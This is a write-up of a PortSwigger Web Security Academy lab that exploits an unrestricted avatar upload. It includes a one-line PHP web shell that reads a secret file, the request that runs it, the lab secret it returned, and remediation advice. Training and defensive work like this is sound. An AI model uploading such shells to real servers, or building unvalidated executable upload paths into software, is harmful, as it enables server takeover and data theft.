# Remote Code Execution via Web Shell Upload

- **Lab:** Remote code execution via web shell upload
- **Platform:** PortSwigger Web Security Academy
- **Category:** File Upload (OWASP A04:2021, Insecure Design; CWE-434, Unrestricted Upload of File with Dangerous Type), remote code execution
- **Difficulty:** Apprentice
- **Tool:** Web browser (PHP web shell crafted locally); Burp optional
- **URL:** https://portswigger.net/web-security/file-upload/lab-file-upload-remote-code-execution-via-web-shell-upload

## Environment & Scope

Isolated training lab on PortSwigger's Web Security Academy. Each lab runs on a dedicated, disposable instance tied to my own account. No third-party or production systems were involved.

## Objective

The account page has an avatar upload that performs no validation on uploaded files before storing them on the server's filesystem, and the directory it serves them from executes PHP. A PHP web shell uploaded as an avatar therefore runs when it is requested. The goal is to upload a shell, read `/home/carlos/secret`, and submit the value.

## Reconnaissance

Logged in as `wiener:peter` and opened "My account", which offers an avatar image upload. The upload accepts any file with no type or content check, and uploaded files are served from `/files/avatars/<name>`. Because that directory runs PHP rather than returning it as static bytes, an uploaded `.php` file is executed on request. The combination of an unrestricted upload and an executable upload directory is the vulnerability.

## Exploitation

### Step 1: Craft and upload a PHP web shell

I created a one-line PHP web shell, `exploit.php`:

```php
<?php echo file_get_contents('/home/carlos/secret'); ?>
```

I uploaded it through the avatar form. It was accepted with no validation.

### Step 2: Execute the shell and read the secret

I requested the uploaded file directly:

```
GET /files/avatars/exploit.php
```

The server executed the PHP and returned the file contents:

```
K595etUgPhDDmufxsVY7BZIjuBjrxEXt
```

That is `/home/carlos/secret`. Submitting it solved the lab. The value is from a disposable lab instance. I used `file_get_contents` rather than a shell command such as `system('cat ...')`, because `/home/carlos` holds two identical secret files and a `cat` would print the value twice, which the lab rejects.

## Impact

An unrestricted upload into a directory that executes code is direct remote code execution. `file_get_contents` is a harmless proof, but the same shell runs arbitrary PHP, so an attacker reads any file the web user can access, runs operating-system commands, and ultimately takes over the server. A feature that looks purely cosmetic, a profile avatar, handed over full code execution on the host.

## Remediation

- **Validate uploads against an allowlist of expected types,** checking the actual file content rather than just the extension or the client-supplied `Content-Type`, and store each file under a server-generated name with a safe extension. This is the root-cause fix.
- **Serve uploaded files from a location that does not execute code.** Use a separate domain or object store, or a directory configured to return static content only with no PHP handler, so an uploaded script is delivered as bytes and never run.
- **Enforce size and type limits and never trust the client filename,** as defence in depth behind the two controls above.

## Key takeaway

The avatar upload validated nothing and the upload directory ran PHP, so a one-line web shell (`file_get_contents` of `/home/carlos/secret`) uploaded as an avatar and then requested returned the secret. An unrestricted upload into an executable directory is remote code execution: validate upload content against an allowlist, and serve uploads from a location that cannot execute them.
